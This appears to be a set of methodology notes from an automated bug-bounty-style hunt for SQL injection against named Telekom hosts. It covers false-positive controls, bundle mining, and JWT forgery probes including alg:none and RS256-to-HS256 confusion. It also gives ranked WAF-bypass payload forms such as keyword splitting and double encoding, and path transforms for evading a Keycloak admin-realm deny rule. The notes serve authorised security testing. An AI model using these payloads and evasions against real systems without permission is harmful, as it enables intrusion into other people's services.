  * **A 401** --  THE AUTH GATE IS DOWNSTREAM OF THE PARAMETER PARSE.  **THE PARAMETER WAS NEVER
    REACHED.**
  * **A 400** --  **AND THE 400 IS **THE SAME** FOR EVERY PARAMETER NAME AND EVERY VALUE** --
    THE ENDPOINT REJECTS UNCONDITIONALLY.  **IF THE MESSAGE CHANGES WITH THE PARAMETER, THE
    PARAMETER **IS** BEING READ, AND THE SURFACE IS LIVE.**

**AND THE TRAP INSIDE THE TRAP:  **AN ERROR PAGE THAT ECHOES THE REQUEST URL MAKES EVERY
PARAMETER LOOK LIKE A HIT,  BECAUSE A LONGER PARAMETER NAME MAKES A LONGER BODY.  **SO THE
VERDICT MUST BE **THE `message` FIELD ONLY**,  WITH THE URL ECHO STRIPPED -- **NOT A LENGTH
COMPARISON.**

**AND THE RULE:  **LABEL IT `VOID` -- **NOT `ECHO`, NOT `CLEAN`, NOT "NO VULNERABILITY".**  **A
VOID MEANS THE PARAMETER IS **UNTESTED**,  AND THE RECORD MUST SAY EXACTLY THAT.**

**THE MEASURED CASES THAT PROVED IT:**  **A CONSENT API WHOSE `?serviceId=` AND `?clientId=`
ANSWER 401 ON EVERY DATA ENDPOINT;  AND A CIBA ENDPOINT THAT ANSWERED **400 "Bad Request"** FOR
**31 DIFFERENT PARAMETER NAMES** OVER **GET** AND **POST** --  **ONE SINGLE DISTINCT OUTCOME --
SO THE PARAMETER NAME WAS NEVER THE ISSUE AND THE SURFACE WAS NEVER REACHED.**

### L-BUNDLEONLYHOST — a host that appears ONLY as a `baseUrl` inside another host's bundle is on
no host list and in no corpus

**THE SEAM:  **A MINER THAT EXTRACTS **PATHS** AND **PARAMETER NAMES** FROM A BUNDLE MISSES THE
**HOST** --  AND THE HOST IS OFTEN THE MOST IMPORTANT THING IN THE BUNDLE.**  **AN API HOST THAT
IS NAMED ONLY INSIDE ANOTHER HOST'S JAVASCRIPT IS ON NO SUBDOMAIN LIST,  IS IN NO RECON CORPUS,
AND HAS NEVER BEEN PROBED.**

**THE FIX IS ONE LINE OF MINING:  **EXTRACT THE **ABSOLUTE URLS** FROM EVERY BUNDLE AND DIFF THE
**HOST** SET AGAINST THE KNOWN HOST SET.  **THE NEW HOSTS ARE THE GAP.**

**AND THE MINER MUST READ THE **CLIENT** CODE, NOT ONLY THE ROUTES:  **THE API CALLS ARE OFTEN
NOT ROUTES AT ALL,  BUT **A FETCH CALL WITH A TEMPLATED PATH** --  `` `${base}/admin/cases/${id}` ``
--  WHICH NO ROUTE-SCRAPER SEES.**

**THE MEASURED CASE:  **A NEXT.JS APP NAMED AN ENTIRE API HOST **ONLY** INSIDE ONE CHUNK,  AND
THAT HOST SERVED A NESTJS API WITH **TWO STRING PARAMETERS** ON **GET** --  THE EXACT CONTEXT
WHERE THE BOOLEAN-AND SHAPE IS BLIND AND THE OR SHAPE BITES.**

**AND THE TWO DISCIPLINES THAT KEEP IT HONEST:  **THE NEW HOST IS STILL IN SCOPE-CHECKED BEFORE
ANY REQUEST,  AND A HOST FOUND ONLY IN A BUNDLE IS **CHARACTERISED**, NOT ASSUMED.**

### L-TOKENVALIDATION — when an API is behind a bearer guard, the decisive question is whether the
signature is verified, and a standard set of cases settles it

**AN API THAT VALIDATES **ENTRA** / **AZURE AD** TOKENS CAN BE FORGED IF IT ONLY **DECODES** THE
JWT.**  **AND THE TEST IS CHEAP:  **THIRTEEN FORGINGS,  ONE REQUEST EACH,  AND THE OUTCOME
COUNTED.**

| the case | what it tests |
|---|---|
| `alg: none` | a token with no signature at all |
| `HS256` with a handful of ordinary secrets | the algorithm-substitution probe |
| **`HS256` signed with **THE ISSUER'S OWN JWKS PUBLIC KEY** -- the RS256-to-HS256 confusion, in both the PEM and the raw `n`+`e` encodings, over several keys | the confusion attack that works when the server picks the algorithm from the header |
| a well-formed token with the wrong `aud` | the claim check |

**AND THE ORACLE:  **IF EVERY CASE GIVES **ONE** IDENTICAL RESPONSE,  THE VALIDATION IS SOUND AND
THERE IS NO INFORMATION LEAK.  **IF THE CASES SPLIT INTO TWO OR MORE RESPONSES,  THE VALIDATION
LEAKS HOW FAR IT GOT --  AND THAT LEAK IS ITSELF A FINDING.**

**AND TO GET THE ISSUER'S KEY,  READ THE **MSAL / OIDC CONFIGURATION OUT OF THE BUNDLE**:  THE
CLIENT ID, THE AUTHORITY (WHICH NAMES THE TENANT), AND THE SCOPES.**  **THE TENANT'S JWKS IS
THEN A PUBLIC URL.**

**AND THE DISCIPLINE:  **THE FORGERY TEST TOUCHES **NO REAL ACCOUNT** AND **NO REAL USER'S DATA**,
AND IT IS ONLY RUN AGAINST AN ENDPOINT THAT HAS ALREADY ANSWERED 401 TO AN UNAUTHENTICATED
REQUEST.**

### L-WAFBYPASSFORMAT — a bypass is proved by "THE EDGE DID NOT SERVE ITS OWN BLOCK PAGE", and a
different carrier is not a bypass at all

**THE MEASURED CLASS, AND THE TWO RULES THAT CAME OUT OF IT.**

**RULE ONE -- THE VERDICT IS A **BODY SIGNATURE**, NOT A STATUS.**  **A WAF'S BLOCK PAGE IS
IDENTIFIABLE:  **SEND THE PAYLOAD,  TAKE THE SIGNATURE OF THE 403 IT RETURNS,  AND THEN A
TRANSFORM THAT COMES BACK WITH A **DIFFERENT** SIGNATURE **REACHED THE APPLICATION.**  **A
DIFFERENT **403** IS **STILL A 403** --  **AND AN EDGE THAT SERVES A DISTINCT PAGE PER BLOCK
REASON MAKES A NAIVE "THE STATUS CHANGED" TEST PRODUCE FALSE BYPASSES.**

**RULE TWO -- A PAYLOAD MOVED TO A DIFFERENT **CARRIER** IS **NOT** A BYPASS OF THE QUERY-STRING
FILTER.**  **PUTTING THE PAYLOAD IN `X-Forwarded-For` TAKES IT **OUT OF THE QUERY STRING** --  THE
EDGE NEVER SAW IT,  SO NOTHING WAS EVADED.  **IT IS A DIFFERENT **CARRIER**,  AND IT MATTERS ONLY
IF THE APPLICATION READS THAT CARRIER INTO A QUERY --  WHICH IS ITS OWN BUG CLASS AND MUST BE
MEASURED SEPARATELY.**

**AND THE TRANSFORMS THAT **MEASURED** A REAL BYPASS,  IN THE ORDER THEY ARE WORTH TRYING:**
  1. **THE INLINE COMMENT** -- `a/**/Nd` -- the first one to work, every time.
  2. **THE TAB** -- `%09` -- a space that is not a space.
  3. **THE NEWLINE** -- `%0a` -- the same.
  4. **THE DOUBLE ENCODING** -- `%2527` -- the edge decodes once, the application twice.
  5. **THE CONCATENATION** -- `||` -- where `OR` is the blocked word.
  6. **THE CASE VARIATION** -- `aNd`.

**AND THE TRANSFORMS THAT **DID NOT** WORK ON A MODERN EDGE:**  **THE UNICODE FULLWIDTH QUOTE,
THE PARAMETER POLLUTION,  AND THE `X-HTTP-Method-Override`.**

**AND THE TEST THAT MUST FOLLOW EVERY BYPASS, OR THE BYPASS PROVES NOTHING:  **THE **IMPACT
TEST**.  **A BYPASS ON A SURFACE WITH NOTHING BEHIND IT IS NOT A FINDING.  **SO ASK TWO
QUESTIONS, BOTH MEASURED:**
  * **THE **SPA TEST** --  **IS THE TARGET PATH'S RESPONSE **BYTE-IDENTICAL** TO THE ROOT'S?**  **IF
    IT IS,  THERE IS NO HANDLER BEHIND THE PATH AND NO DATABASE TO REACH.**
  * **THE **AUTH-GATE TEST** --  **DOES THE APPLICATION ANSWER **401** TO THE BENIGN CONTROL?**  **IF
    IT DOES,  THE BYPAYLOAD REACHED THE APPLICATION AND THE APPLICATION STILL REFUSED IT FOR
    LACK OF AUTHORIZATION --  **SO THE PARAMETER IS **STILL** NEVER READ.**

**AND THE RULE THAT FALLS OUT:  **A BYPASS **WITHOUT** A REACHABLE SURFACE IS **A VOID** --  **AND
THE RECORD MUST SAY "THE EDGE WAS EVADED AND **NOTHING WAS BEHIND IT**",  NOT "A WAF BYPASS WAS
FOUND".**

### L-EXTRACTORBLOCK — a block rule on an identity provider's admin realm is a DEFENCE, and its
bypass is tested with PATH transforms, not query transforms

**AN IDENTITY PROVIDER'S `master` REALM OFTEN ANSWERS **403** ON ITS WELL-KNOWN --  **AND THAT IS
A **DENY RULE IN FRONT OF IT**,  NOT KEYCLOAK'S NORMAL 404.**  **THE DENY RULE IS A DEFENCE,  SO
THE QUESTION IS WHETHER IT CAN BE EVADED --  **AND THE TRANSFORMS THAT EVADE A **QUERY-STRING**
FILTER ARE THE **WRONG** ONES FOR A **PATH** RULE.**

**THE PATH TRANSFORMS, IN THE ORDER THEY ARE WORTH TRYING:**
  1. **THE CASE VARIATION** -- `Master` -- **AND READ THE ANSWER CAREFULLY:  **A **404 "Realm does
     not exist"** MEANS **THE REQUEST REACHED THE IDENTITY PROVIDER** (AND THE REALM NAME IS
     CASE-SENSITIVE);  **A **403** MEANS THE RULE STILL MATCHES.**
  2. **THE URL MATRIX PARAMETER** -- `;jsessionid=x` -- the classic.
  3. **THE DOUBLE SLASH** AND **THE DOT SEGMENT** --  **AND ON A MODERN KEYCLOAK THESE ANSWER
     **400 `missingNormalization`**,  WHICH IS **KEYCLOAK'S OWN PATH VALIDATION** --  **AND THAT
     ANSWER IS THE PROOF THAT THE REPORT-215 BYPASS **DOES NOT** WORK HERE.**
  4. **THE TRAILING SLASH** AND **THE ENCODED SLASH**.

**AND THE COMPANION CLASS:  **A REALM MAY HAVE **NO** `admin-cli` CLIENT AT ALL,  AND THEN THE
WHOLE "ADMIN-CLI PASSWORD GRANT" FINDING CLASS DOES NOT APPLY TO IT.**  **SO THE REALM'S CLIENT
LIST MUST BE **PROBED**, NOT ASSUMED:  **EVERY BUILT-IN CLIENT ID AGAINST THE REALM, AND **THE
ERROR IS THE ANSWER** --  "Client not allowed for direct access grants" (no direct access grants),
"Invalid user credentials" (**the grant IS open** and only the credential is missing),  and
"Invalid client or Invalid client credentials" (**the client does not exist, or it is
CONFIDENTIAL**).**

### L-STABLEWINDOW — the stability gate must ask EVERY control sample, because a per-request RANDOM value can COINCIDE

**THE DEFECT, MEASURED ON A REAL SURFACE (`smnow-uat.telekom.net`,
`/service/transaction/cancel`):**

**THE SERVICENOW SPA SHELL EMITS `var g_serverTime = parseInt("22")` --  **AND IT IS **RANDOM**,
NOT A CLOCK** (six consecutive requests gave **22, 20, 21, 30, 20, 28**).  **IT ALSO EMITS A
64-HEX `g_ck` NONCE.**

**THE OLD STABILITY GATE ASKED **ONE PAIR** OF IDENTICAL CONTROLS:  "DID THEY DIFFER?"  **AND IF
THEY DID NOT,  IT SILENTLY DISABLED THE RESIDUAL-VOID RULE** (because the rule's precondition was
"the two identical controls differed").

**AND A **RANDOM** VALUE CAN COINCIDE.**  **SO THE PAIR (22, 22)  --  TWO SAMPLES THAT HAPPENED
TO MATCH --  SILENTLY DISABLED THE ONLY RULE THAT WAS HOLDING THE LINE,  WHILE THE TWO HALVES
LANDED ON **31** AND **35**  --  **AND THE CLOCK-NOISE DIFFERENCE WAS CALLED A **DIFFERENTIAL**.**

**THREE FALSE DIFFERENTIALS WERE PRODUCED THAT WAY,  AND FIVE IDENTICAL REQUESTS PROVED THE
SURFACE UNSTABLE (13-19 DIFFERING REGIONS,  EVERY ONE OF THEM THE NOISE).**

**THE FIX, IN THREE PARTS:**

1. **THE CONTROL PAIR MUST **BRACKET** THE HALVES** --  **ONE CONTROL IMMEDIATELY BEFORE THE TWO
   HALVES AND ONE IMMEDIATELY AFTER** --  **SO ANY PER-REQUEST VARIATION BETWEEN THE HALVES ALSO
   APPEARS BETWEEN THE CONTROLS.**
2. **THE GATE MUST ASK **EVERY** SAMPLE,  NOT ONE PAIR:  **IF **ANY** TWO OF THE IDENTICAL
   CONTROLS DISAGREE,  THE SURFACE IS `UNSTABLE` --  **A VOID --  AND NO DIFFERENTIAL MAY BE
   RETURNED.**  **FOUR SAMPLES SPREAD OVER THE TASK MAKE A COINCIDENCE OF A ~30-VALUE RANDOM
   VARIABLE EFFECTIVELY IMPOSSIBLE.**
3. **AND THE DIFFERENTIAL IS **RECORDED**,  NOT RETURNED,  AT THE MOMENT IT IS FOUND** --  **THE
   STABILITY DECISION COMES **FIRST**,  BECAUSE IT NEEDS THE CONTROL SAMPLE TAKEN **AFTER** THAT
   SHAPE.**

**AND THE ORDER OF THE VERDICTS IS THEREFORE:  **THE STABILITY GATE FIRST,  THEN THE SHAPES.**

**AND THE GENERAL RULE:  **A STABILITY GATE THAT ASKS **ONE** SAMPLE IS NOT A GATE.**  **A
PER-REQUEST VALUE CAN BE **RANDOM**,  AND **A RANDOM VALUE CAN COINCIDE.**  **ANY GATE THAT
DEPENDS ON A SINGLE PAIR MUST BE **REPLACED** WITH ONE THAT ASKS FOR **AGREEMENT AMONG MANY**.**

### L-BYPASSFORM — a bypass form must SPLIT THE KEYWORD, not surround the operator, and its verdict must reach the record

**THE DEFECT, MEASURED:  **THE HARNESS'S "inline-comment" FORM WAS
`X'/**/AND/**/'1'='1`  --  **WHICH REPLACES THE OPERATOR BUT LEAVES THE WORD **"AND"**
**LITERALLY IN THE URL,  SO THE EDGE STILL MATCHED IT AND IT WAS STILL BLOCKED.**

**THE FORM THAT ACTUALLY WORKS IS THE **WORD SPLIT**:  `X' a/**/Nd '1'='1`  --  **THE EDGE SEES
`a/**/Nd`,  WHICH IS NOT THE WORD "AND",  AND THE APPLICATION SEES `aNd`.**

**AND THE SAME PRINCIPLE FIXES THE TAB AND THE NEWLINE:  **`X' a<TAB>Nd '1'='1`  --  NOT
`X'<TAB>AND<TAB>'1'='1`,  WHICH LEAVES THE WORD INTACT.**

**THE MEASURED RESULT:  **ON `buzzbingo.devops.telekom.de` AND `spa-dev.tsms.telekom.net`,
THE HARNESS'S OLD FORMS WERE ALL `STILL-BLOCKED`,  AND THE WORD-SPLIT, THE TAB, THE NEWLINE AND
THE DOUBLE-URL-ENCODING ALL GOT THROUGH.**

**AND THE SECOND HALF OF THE LESSON,  WHICH IS ABOUT THE HARNESS AND NOT ABOUT THE TARGET:  **THE
BYPASS STAGE RAN **AFTER** THE SWEEP AND ITS VERDICTS WERE ONLY **PRINTED** --  **SO A BYPASSED
PAYLOAD THAT **DIFFERENTIATED** WOULD HAVE NEVER REACHED THE RESULT FILE.**  **THE BYPASSED PAYLOAD
MUST BE **SENT**,  **ADJUDICATED**,  **AND ITS VERDICT MUST BE **THE ROW'S VERDICT**.**

**AND THE THIRD HALF,  ABOUT THE URL QUOTER:  **A **DOUBLE-URL-ENCODED** FORM MUST GO OUT **RAW**,
OR THE HARNESS'S OWN QUOTER ENCODES IT AGAIN** (`%2527` BECOMES `%252527`).  **AND A TAB OR A
NEWLINE MUST BE AN **ESCAPE SEQUENCE** IN THE PAYLOAD STRING,  BECAUSE A RAW CONTROL CHARACTER IN
A REQUEST LINE IS REJECTED BY THE HTTP CLIENT --  **THE QUOTER IS WHAT MAKES THEM SENDABLE.**

**AND THE ORDER OF THE TRANSFORMS,  AS MEASURED:**
  1. **THE WORD SPLIT** -- `a/**/Nd` -- **THE FIRST ONE TO WORK, EVERY TIME.**
  2. **THE DOUBLE URL ENCODING** -- `%2527` -- **SENT RAW.**
  3. **THE TAB** AND **THE NEWLINE** -- **INSIDE THE WORD.**
  4. **THE CONCATENATION** -- `||` -- where `OR` is the blocked word.
  5. **THE CASE VARIATION** -- `aNd`.

**AND THE ONES THAT **DID NOT** WORK:  **THE UNICODE FULLWIDTH QUOTE,  THE PARAMETER POLLUTION,
AND THE `X-HTTP-Method-Override`.**

---

### L-SERVERSTATE — THE SERVER MUST HAVE ANSWERED THE SAME WAY FOR EVERY REQUEST IN THE PAIR

**THE ARBITER'S JOB IS TO COMPARE TWO BODIES AND DECIDE WHETHER THE DIFFERENCE IS THE INJECTION.
**BUT IF IT NEVER ASKS **WHETHER THE SERVER ANSWERED THE SAME WAY TWICE**,  IT WILL COMPARE TWO
DIFFERENT SERVER STATES AND CALL THE DIFFERENCE A DIFFERENTIAL.**

**THIS WAS MEASURED TWICE,  ON REAL ROWS,  AND IT PRODUCED **FIFTY-NINE** FALSE DIFFERENTIALS:**

| the measured row | the A half | the B half | the truth |
|---|---|---|---|
| **THE EDGE BLOCKED ONE HALF** | `403` -- **THE EDGE'S OWN BLOCK PAGE** | `200` -- **THE APPLICATION'S PAGE** | **the WAF, not the injection** |
| **THE RATE LIMITER FIRED MID-PAIR** | `401` -- **AN XML ERROR DOCUMENT** | `429 {"message":"Rate limit exceeded."}` | **the limiter, not the injection** |

**AND THE FIX IS THE RULE THE HUNT ALREADY HAD, GENERALISED:  **"A BYPASS IS PROVED BY '**THE EDGE
DID NOT SERVE ITS OWN BLOCK PAGE**' (BY **BODY SIGNATURE**) -- **NOT BY "THE STATUS CHANGED"**"  **THE
GENERAL FORM OF THAT IS:  **EVERY REQUEST IN THE PAIR MUST HAVE GOT THE **SAME** ANSWER.**

**SO THE ARBITER TAKES THE STATUS OF EVERY REQUEST IN THE PAIR --  THE CONTROL BEFORE,  THE
CONTROL AFTER,  AND THE TWO HALVES --  AND REFUSES TO ADJUDICATE WHEN THEY DISAGREE.**  **THE
VERDICT IS `STATE-CHANGED`,  WHICH IS A **VOID**,  NOT A DIFFERENTIAL.**

**AND THE STATUS GATE MUST BE CHECKED **BEFORE** ANY BODY COMPARISON,  BECAUSE A PAIR THAT CAME
FROM TWO SERVER STATES IS NOT A PAIR.**

**AND THE SECOND HALF:  **THE BYPASS STAGE MUST CHECK **BOTH** HALVES FOR A BLOCK.  **ASKING ONLY
"IS THE **A** HALF BLOCKED?" AND THEN COMPARING THE A HALF AGAINST THE B HALF COMPARES **THE
APPLICATION'S PAGE** AGAINST **THE EDGE'S BLOCK PAGE** WHEN THE EDGE BLOCKED THE **B** HALF.**

### L-REPLAY — A DIFFERENTIAL THAT DOES NOT REPRODUCE IS NOT A DIFFERENTIAL

**SOME HOSTS CARRY A **RANDOM** PER-REQUEST VALUE --  **THE SERVICENOW SPA SHELL'S RANDOM HEX IS
THE STANDING EXAMPLE.**  **AND A RANDOM VALUE MEANS **TWO** IDENTICAL CONTROL REQUESTS CAN
**COINCIDE** (BOTH CACHE HITS)  **WHILE THE TWO HALVES STRADDLE A CACHE MISS.**

**SO THE EVERY-SAMPLE STABILITY GATE **CANNOT** CATCH IT:  **THE TWO CONTROL SAMPLES **AGREE**,
AND THAT IS EXACTLY WHAT THE GATE IS LOOKING FOR.**

**THE MEASUREMENT:  **ON `cicdpipe.sdx.telekom.net/stats.do?sysparm_id=` THE TWO HALVES DIFFERED IN
**107** REGIONS,  **AND EVERY ONE OF THEM WAS A RANDOM HEX** (`6f66bc`, `8899d24c54b159c42`,
`05e22c685c`).  **AND THE CONTROL PAIR DIFFERED TOO --  **THE BODY LENGTH ALTERNATED BETWEEN
**21 329** AND **21 341** BYTES.**

**THE FIX SETTLES IT RATHER THAN PROBABILISING IT:  **SEND THE PAIR **AGAIN**.**

> **A REAL INJECTION DIFFERENTIALS **EVERY** TIME.  **A RANDOM VALUE DIFFERENCES **ONCE**.**

**SO A DIFFERENTIAL THAT DOES NOT REPRODUCE IS `NON-REPRODUCING`  --  **A VOID.**  **AND THIS IS
CHEAP:  **THE REPLAY COSTS **TWO** REQUESTS AND ONLY RUNS ON THE ROWS THAT ALREADY LOOKED LIKE A
DIFFERENTIAL.**

**AND THE GENERAL FORM:  **A DIFFERENTIAL IS **NOT** A FINDING UNTIL IT **REPRODUCES**.  **AND A
TRIAGER WILL ASK YOU TO SHOW IT TWICE.**

### L-PIPEDEADLOCK — A CAPTURED-STDOUT SUBPROCESS DEADLOCKS ON THE PIPE BUFFER, AND IT LOOKS EXACTLY
LIKE "THE TARGET HUNG"

**`subprocess.run(..., capture_output=True)` MEANS THE CHILD'S STDOUT IS A PIPE THAT THE PARENT
ONLY READS **AFTER** THE CHILD EXITS.**  **SO ONCE THE CHILD WRITES MORE THAN THE PIPE BUFFER
(**64 KB** ON WINDOWS),  **THE CHILD BLOCKS ON `write()` AND NEVER EXITS**  --  **AND THE PARENT
WAITS FOREVER.**

**THE SYMPTOM IS **MISLEADING**:  **THE CHILD LOOKS HUNG,  AND THE NATURAL CONCLUSION IS "A HOST
HUNG"**  --  **WHICH IS **ALSO** A REAL FAILURE MODE,  **SO THE TWO ARE EASILY CONFUSED.**

**THE FIX IS ONE LINE:  **GIVE THE CHILD A **FILE** TO WRITE TO,  **NOT** A PIPE.**

```python
with open(logf, 'w', encoding='utf-8', errors='replace') as fh:
    rc = subprocess.call([PY, script, ...], cwd=HERE, stdout=fh,
                         stderr=subprocess.STDOUT, timeout=DEADLINE + 600)
```

**AND THE TELL:  **IF THE CHILD'S OUTPUT IS **ALREADY ON DISK** AND COMPLETE  --  **THE RESULT FILE
IS THERE WITH ITS FULL CONTENT**  --  **THEN THE CHILD DID **NOT** HANG ON THE NETWORK,  **IT
DEADLOCKED ON ITS OWN OUTPUT.**

**AND THE SECOND TELL:  **A PIPELINE (`| tail`) **ALSO** FILLS THE PIPE**  --  **AND `tail` DOES NOT
FLUSH PER LINE**,  **SO A BACKGROUND TASK WRITING TO A PIPE CAN LOOK COMPLETELY EMPTY WHILE IT IS
WORKING PERFECTLY.**

### L-VOCABNOISE — A BARE JAVASCRIPT OBJECT KEY IS NOT A PARAMETER, AND THE TERNARY OPERATOR MATCHES
`?name=`

**THE PARAMETER VOCABULARY A HARNESS SENTS DECIDES WHAT IT FINDS,  **AND TWO NAIVE EXTRACTORS
SPEND THE WHOLE BUDGET ON NOISE:**

| the naive extractor | what it returns | the truth |
|---|---|---|
| **ANY** `key:` in **ANY** javascript object | `a`, `E`, `M`, `O`, `S`, `_.from`, `a.left` | **BUNDLE CONSTANTS** |
| **`[?&]name=`** over the whole bundle | `A`, `A.type`, `Ct.innerHTML`, `Number.NEGATIVE_INFINITY` | **THE **TERNARY OPERATOR** -- `cond ? a = b : c` CONTAINS `?a=`** |

**AND THE FIXES, IN THE ORDER THEY MATTER:**
  1. **THE QUERY-STRING EXTRACTION MUST BE SCOPED TO **STRING LITERALS**.**  **A REAL QUERY
     STRING NAME LIVES INSIDE A STRING (`"?name="`);  **THE TERNARY OPERATOR LIVES IN CODE.**
  2. **THE CONFIG-OBJECT CONTEXT MUST BE AN **ARGUMENT POSITION** --  **A `{` OR A `,`
     IMMEDIATELY BEFORE `params:`/`query:`/`data:`/`body:`**  --  **NOT THE BARE KEY,  WHICH IN A
     MINIFIED BUNDLE IS EVERY OBJECT LITERAL.**
  3. **A SINGLE LETTER,  OR A LETTER AND A DIGIT,  IS A **MINIFIER**,  NOT A PARAMETER.**

**AND THE DOTTED-NAME RULE,  WHICH IS THE SUBTLE ONE:  **A DOTTED NAME IS A PARAMETER **ONLY IF ITS
PREFIX IS A KNOWN SERVER-SIDE FAMILY** (`sysparm_`, `sys_`, `ni.`, `sp.`, `oid`).  **OTHERWISE IT IS
A **JAVASCRIPT PROPERTY PATH** --  `Ct.innerHTML`, `Number.NEGATIVE_INFINITY`, `a.constructor`,
`_.from`  --  **AND THOSE ARE NOT PARAMETERS.**  **AND THE EXCEPTION PROVES THE RULE:  **SERVICENOW'S
`ni.noecho.user_name` **IS** A PARAMETER,  **AND `ni.` IS A KNOWN FAMILY.**

**AND THE THREE PLACES A PARAMETER NAME **REALLY** LIVES,  IN ORDER OF TRUST:**
  1. **A QUERY STRING THE APPLICATION ITSELF WRITES**  --  **THE SERVER READS IT.**
  2. **A FORM INPUT THE APPLICATION ITSELF RENDERS**  --  **THE SERVER READS IT,  **AND A FORM IS
     ALSO THE **POST** CANDIDATE.**
  3. **AN API-CLIENT CONFIG OBJECT** IN ITS OWN BUNDLE  --  `axios.get(u, {params: {name: v}})`.

### L-SWALLOWEDEXC — A HARNESS THAT SWALLOWS ITS OWN EXCEPTIONS PRODUCES A VACUOUS ZERO WITH A ZERO
EXIT CODE

**`except Exception: pass` AROUND A WORKER'S RESULT TURNED **480** OF **488** HARVES INTO
**NOTHING**,  **AND THE SCRIPT STILL EXITED **0** AND PRINTED A CLEAN SUMMARY.**

**THE OUTPUT SAID: "**the kinds: {'DEAD': 8}**"  --  **AND THE EVIDENCE FILE WAS **TWO** BYTES OF
JSON.**  **A READER WOULD HAVE BELIEVED IT.**

**THE FIX IS BOTH PARTS:**
  * **COLLECT THE FAILURES AND **PRINT** THEM**  --  `failed.append((host, repr(e)))`.
  * **AND ASSERT THE COUNT**:  **IF THE NUMBER OF RESULTS IS NOT THE NUMBER OF INPUTS,  **SAY SO**,
    **AND EXIT NON-ZERO.**

**AND THE GENERAL FORM:  **A HARNESS THAT CANNOT FAIL LOUDLY MUST NOT BE ALLOWED TO REPORT A ZERO.**

### L-COVERAGEHOSTCOUNT — "ZERO DIFFERENTIALS" WITHOUT THE HOST COUNT IS UNINTERPRETABLE

**THE ESTATE HAD **740** HOSTS WHOSE CONTROL REQUEST REACHED A REAL APPLICATION.  **THE SQLi
CORPORA REACHED **68** OF THEM.  **AND **672** HOSTS WITH A LIVE APPLICATION RECEIVED **NO** SQLi
TASK AT ALL**  --  **OF WHICH **184** ARE STATIC OBJECT STORES,  **LEAVING **488** REAL
APPLICATIONS NEVER PROBED.**

**AND THE WORST OF IT:  **THE ESTATE-WIDE SWEEP **DID** TOUCH ALL **740**  --  **BUT WITH **ONE**
PARAMETER (`id`),  **AT **ONE** PATH (`/`),  **WITH **ONE** SHAPE,  **AND IT READ **THE WAF VERDICT**
OFF IT,  **NOT A DIFFERENTIAL.**

**AND THE SECOND COVERAGE LOSS IS INSIDE THE CORPUS:  **A CAP OF EIGHT PARAMETER NAMES PER HOST
LEFT **969** MINED NAMES **NEVER SENT**,  **ON **43** HOSTS.**

**AND THE THIRD IS THE **VECTORS**:  **A `GET`-PLUS-QUERY-STRING HARNESS **CANNOT** REACH A
**POST BODY**,  **A **PATH SEGMENT**,  **A HEADER** OR **A COOKIE**  --  **AND THE CLASSIC PRODUCT
PARAMETERS (`sysparm_query`, `jql`, `repo=`)  **LIVE IN THE **SERVER'S** CODE,  NOT IN THE
**CLIENT'S** BUNDLE**,  **SO A MINED NAME LIST **NEVER** CONTAINS THEM.**

**THE RULE:  **A NEGATIVE IS ONLY AS GOOD AS THE **COVERAGE** IT IS STATED OVER.**  **ALWAYS REPORT
THE HOST COUNT,  THE PATH COUNT,  THE PARAMETER COUNT AND THE VECTOR LIST ALONGSIDE "ZERO
DIFFERENTIALS"  --  **AND IF THE COVERAGE WAS THIN,  **THE VERDICT IS **"UNCOVERED"**,  NOT
"NEGATIVE".**

**AND THE COROLLARY,  WHICH IS THE ONE THAT BIT THIS HUNT:  **THE ESTATE'S OWN "CLEAN" SQLi
VERDICTS WERE ALL PRODUCED BY **ONE** SHAPE  --  **AND THE SHAPE WAS **PROVED BLIND** (THE BOOLEAN-AND
PAIR CANNOT DIFFER ON AN **EXACT-MATCH** OR **NUMERIC** PARAMETER).  **SO EVERY "ECHO" FROM EVERY
OLDER SWEEP IS **SUSPECT**,  AND THE RE-SWEEP MUST USE THE **FULL LADDER**  --  **STRING-AND,
NUMERIC-AND AND **STRING-OR**  --  **NOT JUST THE ONE THAT WORKS ON A LISTING PAGE.**

---

### L-SEARCHORACLE — A SURFACE THAT REFLECTS THE PARAMETER NEEDS A **NULL CONTROL**, BECAUSE ITS TWO HALVES ARE TWO DIFFERENT TERMS

**THE HUNT'S ARBITER WAS BUILT FOR A **BLIND** ORACLE:  **A SURFACE THAT DOES NOT **REFLECT** THE
PARAMETER,  **WHERE THE RESPONSE IS THE SAME WHATEVER THE VALUE IS.**  **AND ON A SURFACE THAT
**DOES** REFLECT,  **THE WHOLE-PAGE COMPARISON IS **STRUCTURALLY VOID**,  **AND THE ARBITER WILL
CALL IT A DIFFERENTIAL.**

**WHY:  **THE TWO HALVES OF A BOOLEAN PAIR ARE **TWO DIFFERENT SEARCH TERMS**,  **SO THEY RETURN
**TWO DIFFERENT RESULT SETS** EVEN WITH **NO** INJECTION AT ALL.**  **AND THE SURFACE ALSO
EMBEDS **A HASH OF THE QUERY STRING**  --  **TYPO3's `cHash` IS AN HMAC OF IT**  --  **SO TWO
DIFFERENT TERMS ALWAYS PRODUCE DIFFERENT PAGES,  AND THE HASH IS A **DETERMINISTIC** FUNCTION OF
THE PAYLOAD,  **NOT RANDOM NOISE,  **SO THE STABILITY GATE **CANNOT** MASK IT.**  **THE GATE
PASSES** (two identical control requests produce the same `cHash`)  **AND THE HALVES DIFFER **BY
CONSTRUCTION**.**

**THE NULL CONTROL IS ONE PAIR,  AND IT IS DECISIVE:**

> **SEND TWO TERMS WITH **THE SAME SQL TRUTH VALUE** AND **THE SAME LENGTH**:
>   * **BOTH TRUE:**  `X' AND '1'='1'`  AND  `X' AND '2'='2'`
>   * **BOTH FALSE:** `X' AND '1'='2'`  AND  `X' AND '2'='1'`
>
> **IF THE PARAMETER WERE CONCATENATED INTO SQL,  **BOTH** HALVES OF EACH PAIR WOULD RETURN **THE
> SAME** RESULT SET.  **SO ANY DIFFERENCE PROVES THE DIFFERENCE IS **THE TERM**,  NOT THE SQL.**

**THE MEASUREMENT, ON TWO TYPO3 SEARCH ENDPOINTS:**

| the pair | the A | the B | the delta |
|---|---|---|---|
| **both TRUE** | 46 148 | 46 738 | **+590** -- **DIFFERENT** |
| **both FALSE** | 46 837 | 46 837 | **+0** -- **IDENTICAL** |
| **the OR pair** | 47 198 | 52 416 | **+5 218** -- **THE FALSE HALF IS BIGGER** |

**AND THE SECOND, INDEPENDENT CHECK IS FREE:  **THE SIGN.  **FOR AN INJECTION,  **THE "TRUE" HALF
MUST RETURN **MORE** ROWS**  --  **SO `OR '1'='1'` MUST BE **BIGGER** THAN `OR '1'='2'`.**  **IF THE
FALSE HALF IS BIGGER,  **IT IS **NOT** AN INJECTION**,  **AND NO FURTHER REQUESTS ARE NEEDED.**

